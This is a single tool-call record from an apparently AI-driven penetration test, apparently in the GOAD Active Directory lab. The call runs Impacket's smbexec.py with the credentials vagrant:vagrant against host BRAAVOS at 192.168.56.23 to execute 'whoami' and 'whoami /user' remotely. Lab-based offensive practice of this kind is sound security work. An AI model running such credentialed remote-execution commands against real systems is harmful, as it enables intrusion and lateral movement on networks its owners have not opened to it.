# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 smbexec 获取 BRAAVOS 上的 whoami 与 SID 输出","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"cd /tmp/goad \u0026\u0026 echo '=== smbexec vagrant@BRAAVOS whoami ==='; timeout 90 python3 ~/.local/bin/smbexec.py vagrant:vagrant@192.168.56.23 'whoami' 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn' | tail -12; echo '=== smbexec whoami /user ==='; timeout 90 python3 ~/.local/bin/smbexec.py vagrant:vagrant@192.168.56.23 'whoami /user' 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn' | tail -10","timeout":240},"identifier":"braavos_smbexec_whoami"}
```

